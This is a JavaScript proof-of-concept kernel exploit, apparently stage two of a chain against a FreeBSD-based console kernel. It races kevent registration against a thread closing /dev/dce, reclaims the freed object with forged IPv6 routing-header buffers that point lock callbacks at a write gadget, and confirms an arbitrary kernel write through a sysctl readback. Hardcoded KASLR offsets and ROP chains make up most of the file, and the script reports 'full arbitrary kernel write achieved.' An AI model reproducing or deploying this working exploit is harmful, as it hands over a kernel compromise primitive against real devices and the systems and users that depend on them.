// F7 STAGE-2: first REAL arbitrary kernel write via the Stage-1 pipeline + userland-stage arming.
// Hypothesis under test: SMAP is off in this context (the whole ROP runs with RSP in the userland
// stage, so the kernel reads control data from userland without faulting). If so, the F7 write gadget
// can take kl_lockarg = a USERLAND stage buffer VA (known at build time) and read its write operands
// from there. Identical Stage-1 machinery (24-key race, thr_new close, 8x RTHDR-152 reclaim, F12 slide
// self-check, sel=6/filter-13 arm) EXCEPT the reclaim knlist is armed with the WRITE GADGET instead of
// the benign mtx, and we read the target back via sysctl to confirm.
//   Write gadget 0x806377a0 (stub 0x804699e0, CFI idx 0x710<=0x8ca): rcx=*(rdi+0x18); rax=*(rdi);
//   rcx=*(rcx+0x88); *(rax+0x10)=rcx. rdi=kl_lockarg=arm (stage). arm[0]=T-0x10, arm[0x18]=arm,
//   arm[0x88]=MARKER  =>  *T = MARKER. T = kern.ps_arg_cache_limit global (8-byte u_long, benign).
//   kl_lock AND kl_unlock both = write stub (use-site calls both with rdi=kl_lockarg; idempotent write).
// VERDICT: WRITE CONFIRMED (fire==0 AND sysctl_post==MARKER, pre!=MARKER) => SMAP-off + arbitrary write.
//   race not won => benign, re-run. FIRED-but-unchanged => write missed (SMAP on? wrong RVA?) inspect.
// CRASH paths (accepted): race-won+reclaim-missed (CFI panic, as Stage 1); SMAP actually ON (fault
// reading arm); wrong target RVA. SLIDE verified vs F12 each run. Never reopen /dev/dce pre-fire. Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const SYS_CLOSE = 0x6, SYS_OPEN = 0x5, SYS_SOCKET = 0x61, SYS_SETSOCKOPT = 0x69, SYS___SYSCTL = 0xca;
const SYS_WRITE = 0x4, SYS_RECVFROM = 0x1d, SYS_NANOSLEEP = 0xf0, SYS_KQUEUE = 0x16a, SYS_KEVENT = 0x16b;
const SYS_THR_NEW = 0x1c7, SYS_THR_EXIT = 0x1af, SYS_CPUSET_SETAFFINITY = 0x1e8;
const AF_ROUTE = 17, SOCK_RAW_L = 3, RTM_VERSION = 5, RTM_GET = 4;
const RTA_DST = 0x1, RTA_GENMASK = 0x8, RTA_AUTHOR = 0x40, RTM_HDR = 0x98, SO_USELOOPBACK = 0x40, MSG_DONTWAIT = 0x80;
const LVL_IPV6 = 41, OPT_RTHDR = 51;
const DCE_FILTER = 0xfff3, EV_ADD = 0x0001, SEL = 6;
const CPU_LEVEL_WHICH = 3, CPU_WHICH_TID = 1, CPUSET_SIZE = 0x10, MAIN_CORE = 4, CHILD_CORE = 5;
const N_KEYS = 24, N_RECLAIM = 8, CHILD_DONE = 0xd0c2;
// --- per-boot KASLR (VERIFIED vs F12 each run; update only on reboot) ---
const SLIDE = 0x4f960000n;
const WRITE_STUB = 0xffffffff804699e0n + SLIDE;   // CFI-valid jump-thunk -> write gadget 0x806377a0 (idx 0x710)
const T_TARGET = 0xffffffff8243ad90n + SLIDE;     // &kern.ps_arg_cache_limit (u_long, RD+WR, benign)
const MARKER = 0x00000000d00dfeedn;               // 8-byte marker written to the target
const GUARD_UNSLID = 0xffffffff83b5c310n;         // &__stack_chk_guard (F12 anchor)
const SYSCTL_NAME = 'kern.ps_arg_cache_limit';    // depth-2 MIB: [CTL_KERN, <auto>]
// AF_INET, AF_INET6, SOCK_DGRAM, SOL_SOCKET, O_RDWR from core.js.

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const t = native_context.targets;

  const path = malloc(16); const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  // ---- stage arming buffer (known userland VA) : *T = MARKER via the gadget ----
  const arm = malloc(0x98);
  for (let i = 0; i < 0x98; i += 8) write64(arm + i, 0n);
  write64(arm + 0x00, T_TARGET - 0x10n);   // rax = *(rdi)      = T-0x10  -> *(rax+0x10)=*T
  write64(arm + 0x18, BigInt(arm));        // rcx = *(rdi+0x18) = arm (self)
  write64(arm + 0x88, MARKER);             // rcx = *(rcx+0x88) = MARKER

  // ---- N distinct kevent structs (selector 6, unique keys) ----
  const kevs = [];
  for (let k = 0; k < N_KEYS; k++) {
    const kv = malloc(0x20);
    for (let i = 0; i < 0x20; i += 8) write64(kv + i, 0n);
    write64(kv + 0x00, (BigInt(SEL) << 48n) | BigInt(k + 1));
    write16(kv + 0x08, DCE_FILTER); write16(kv + 0x0a, EV_ADD);
    kevs.push(kv);
  }

  // ---- forged WRITE-GADGET reclaim buffer (152B RTHDR, 256 zone) ----
  const sbuf = malloc(152);
  for (let i = 0; i < 152; i += 8) write64(sbuf + i, 0n);
  write8(sbuf + 1, 0x12); write8(sbuf + 3, 9);     // RTHDR len/segleft
  write64(sbuf + 0x30, 0n);                         // O+0x30 kl_list = empty
  write64(sbuf + 0x38, WRITE_STUB);                 // O+0x38 kl_lock   = write stub
  write64(sbuf + 0x40, WRITE_STUB);                 // O+0x40 kl_unlock = write stub (both fire the write)
  write64(sbuf + 0x58, BigInt(arm));                // O+0x58 kl_lockarg = stage arming VA (SMAP-off)
  write32(sbuf + 0x60, 0);                          // O+0x60 autodestroy = 0

  // ---- sysctl name2oid + value buffers ----
  const n2o = malloc(8); write32(n2o + 0, 0); write32(n2o + 4, 3);   // MIB {0,3} = name2oid
  const namestr = malloc(SYSCTL_NAME.length + 1);
  for (let i = 0; i < SYSCTL_NAME.length; i++) write8(namestr + i, SYSCTL_NAME.charCodeAt(i));
  write8(namestr + SYSCTL_NAME.length, 0);
  const mib = malloc(16);                           // resolved MIB ints land here
  const miblen = malloc(8); write64(miblen, 16n);
  const valpre = malloc(16); write64(valpre, 0n); write64(valpre + 8, 0n);
  const vlpre = malloc(8); write64(vlpre, 8n);
  const valpost = malloc(16); write64(valpost, 0n); write64(valpost + 8, 0n);
  const vlpost = malloc(8); write64(vlpost, 8n);

  // ---- F12 RTM_GET (slide self-check) ----
  const d = RTM_HDR, g = d + 0x10, au = g + 0x100, msglen = au + 0x100;
  const msg = malloc(msglen);
  for (let i = 0; i < msglen; i += 8) write64(msg + i, 0n);
  write16(msg + 0x00, msglen); write8(msg + 0x02, RTM_VERSION); write8(msg + 0x03, RTM_GET);
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR); write32(msg + 0x14, 0x13371337);
  write8(msg + d, 0x10); write8(msg + d + 1, AF_INET); write32(msg + d + 4, 0x0100007f);
  write8(msg + g, 0xff); write8(msg + au, 0xff); write8(msg + au + 1, AF_INET6);
  const reply = malloc(0x800);
  const one = malloc(4); write32(one, 1);
  const ts = malloc(0x10); write64(ts, 0n); write64(ts + 8, 2000000n);

  // ---- child ROP: pin, close(dce_fd), marker, thr_exit ----
  const child_rop = malloc(0x400), child_stack = malloc(0x100), child_tls = malloc(0x100);
  for (let i = 0; i < 0x100; i += 8) write64(child_tls + i, 0n);
  const cmark = malloc(8); write64(cmark, 0n);
  const child_mask = malloc(CPUSET_SIZE); write64(child_mask, 0n); write64(child_mask + 8, 0n);
  write8(child_mask + (CHILD_CORE >> 3), 1 << (CHILD_CORE & 7));
  const main_mask = malloc(CPUSET_SIZE); write64(main_mask, 0n); write64(main_mask + 8, 0n);
  write8(main_mask + (MAIN_CORE >> 3), 1 << (MAIN_CORE & 7));
  const thr_param = malloc(0x68); for (let i = 0; i < 0x68; i += 8) write64(thr_param + i, 0n);

  let p = child_rop; const emit = (v) => { write64(p, v); p += 8; };
  const close_fd_slot = [];
  emit(t.pop_rax); emit(SYS_CPUSET_SETAFFINITY); emit(t.pop_rdi); emit(CPU_LEVEL_WHICH);
  emit(t.pop_rsi); emit(CPU_WHICH_TID); emit(t.pop_rdx); emit(-1); emit(t.pop_rcx); emit(CPUSET_SIZE);
  emit(t.pop_r8); emit(child_mask); emit(t.syscall_wrapper);
  emit(t.pop_rax); emit(SYS_CLOSE); emit(t.pop_rdi); close_fd_slot.push(p); emit(0); emit(t.syscall_wrapper);
  emit(t.pop_rdi); emit(cmark); emit(t.pop_rax); emit(CHILD_DONE); emit(t.store_rax);
  emit(t.pop_rax); emit(SYS_THR_EXIT); emit(t.pop_rdi); emit(0); emit(t.syscall_wrapper);
  write64(child_stack + 0xe8, child_rop);
  write64(thr_param + 0x00, t.pop_rsp); write64(thr_param + 0x10, child_stack);
  write64(thr_param + 0x18, 0xf0); write64(thr_param + 0x20, child_tls); write64(thr_param + 0x28, 0x100);

  // ---- main call sequence ----  (slot 0 = getpid; first push = slot 1)
  const calls = [];
  const push = (c) => { calls.push(c); return calls.length; };   // returns slot index of c

  const fsock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW_L, 0]);
  const fopt = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  const fwr = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  const fnap = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const frd = poc_syscall(SYS_RECVFROM, [0, reply, 0x800, MSG_DONTWAIT, 0, 0]);
  fsock.forward = [{ to: fopt, arg: 0 }, { to: fwr, arg: 0 }, { to: frd, arg: 0 }];
  push(fsock); push(fopt); push(fwr); push(fnap); const s_frd = push(frd);

  // resolve MIB by name, then read the target BEFORE the write
  const resolve = poc_syscall(SYS___SYSCTL, [n2o, 2, mib, miblen, namestr, SYSCTL_NAME.length]);
  const preread = poc_syscall(SYS___SYSCTL, [mib, 2, valpre, vlpre, 0, 0]);
  const s_resolve = push(resolve); const s_pre = push(preread);

  const pin = poc_syscall(SYS_CPUSET_SETAFFINITY, [CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, CPUSET_SIZE, main_mask]);
  const op = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]); op.store_abs = close_fd_slot;
  const kq = poc_syscall(SYS_KQUEUE, []);
  const spawn = poc_syscall(SYS_THR_NEW, [thr_param, 0x68]);
  push(pin); const s_op = push(op); const s_kq = push(kq); const s_spawn = push(spawn);

  const kqfwd = [];
  let s_race0 = 0;
  for (let k = 0; k < N_KEYS; k++) { const c = poc_syscall(SYS_KEVENT, [0, kevs[k], 1, 0, 0, 0]); kqfwd.push({ to: c, arg: 0 }); const s = push(c); if (k === 0) s_race0 = s; }
  for (let m = 0; m < N_RECLAIM; m++) {
    const sk = poc_syscall(SYS_SOCKET, [AF_INET6, SOCK_DGRAM, 0]);
    const so = poc_syscall(SYS_SETSOCKOPT, [0, LVL_IPV6, OPT_RTHDR, sbuf, 152]);
    sk.forward = [{ to: so, arg: 0 }]; push(sk); push(so);
  }
  let s_fire0 = 0;
  for (let k = 0; k < N_KEYS; k++) { const c = poc_syscall(SYS_KEVENT, [0, kevs[k], 1, 0, 0, 0]); kqfwd.push({ to: c, arg: 0 }); const s = push(c); if (k === 0) s_fire0 = s; }
  kq.forward = kqfwd;

  const postread = poc_syscall(SYS___SYSCTL, [mib, 2, valpost, vlpost, 0, 0]);
  const s_post = push(postread);

  st = {
    backing, cmark_off: cmark - backing, reply_off: reply - backing,
    valpre_off: valpre - backing, valpost_off: valpost - backing, miblen_off: miblen - backing,
    frd: s_frd, resolve: s_resolve, pre: s_pre, op: s_op, kq: s_kq, spawn: s_spawn,
    race0: s_race0, fire0: s_fire0, post: s_post,
  };
  return calls;
}

function poc_main() {
  if (!st) { beacon('F7S2', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const q = (off) => { let v = 0n; for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(stage_view.getUint8(off + k)); return v; };
  const cmk = stage_view.getUint32(st.cmark_off, true) >>> 0;

  // slide self-check from the F12 leak
  const b = new Uint8Array(0x800);
  for (let i = 0; i < 0x800; i++) b[i] = stage_view.getUint8(st.reply_off + i);
  let author = -1;
  for (let i = RTM_HDR; i + 1 < 0x800; i++) { if (b[i] === 0xff && b[i + 1] === 0x1c) { author = i; break; } }
  let slideOK = '?', stale = false;
  if (author >= 0) {
    let r15 = 0n; for (let k = 7; k >= 0; k--) r15 = (r15 << 8n) | BigInt(b[author + 0xa8 + k] | 0);
    const leaked = r15 - GUARD_UNSLID;
    stale = leaked !== SLIDE;
    slideOK = stale ? `MISMATCH leaked=0x${leaked.toString(16)} -> DO NOT TRUST` : `OK(0x${SLIDE.toString(16)})`;
  }
  const pre = q(st.valpre_off), post = q(st.valpost_off);
  beacon('F7S2', `open=${slot(st.op)} kq=${slot(st.kq)} thr_new=${slot(st.spawn)} child_done=${cmk === CHILD_DONE ? 1 : 0} resolve=${slot(st.resolve)} slide=${slideOK}`);
  flush_beacons();
  beacon('F7S2', `sysctl_pre=0x${pre.toString(16)} sysctl_post=0x${post.toString(16)} MARKER=0x${MARKER.toString(16)} T=0x${T_TARGET.toString(16)}`);
  flush_beacons();

  let fire = '', fired = 0;
  for (let k = 0; k < 24; k++) { const fc = slot(st.fire0 + k); fire += (k ? ',' : '') + fc; if (fc === 0) fired++; }
  beacon('F7S2', `fire_kevent=[${fire}] fired=${fired}`); flush_beacons();

  let v;
  if (stale) v = 'SLIDE stale (reboot?) — forged VAs invalid; update SLIDE. Did NOT trust this run.';
  else if (slot(st.resolve) !== 0) v = `name2oid FAILED (resolve=${slot(st.resolve)}) — read-back unusable this run; the write may still have occurred (T is from arg1 directly). Fix the MIB name/number; re-run.`;
  else if (post === MARKER && pre !== MARKER) v = `WRITE CONFIRMED: *T went 0x${pre.toString(16)} -> 0x${post.toString(16)} = MARKER, fired=${fired}. SMAP is OFF in-context and the F7 write-what-where primitive works end-to-end on 14.00 with userland-stage arming. Full arbitrary kernel write achieved; linchpin dissolved.`;
  else if (fired > 0 && post !== MARKER) v = `FIRED (${fired}) but sysctl unchanged (post=0x${post.toString(16)}). Write did NOT land: SMAP may be ON (fault swallowed?), or wrong target/stub RVA, or reclaim missed. Inspect — do NOT assume SMAP-off.`;
  else v = `race not won (fired=0). No crash = safe. Re-run to catch window (b).`;
  beacon('F7S2', `VERDICT ${v}`);
  flush_beacons();
}
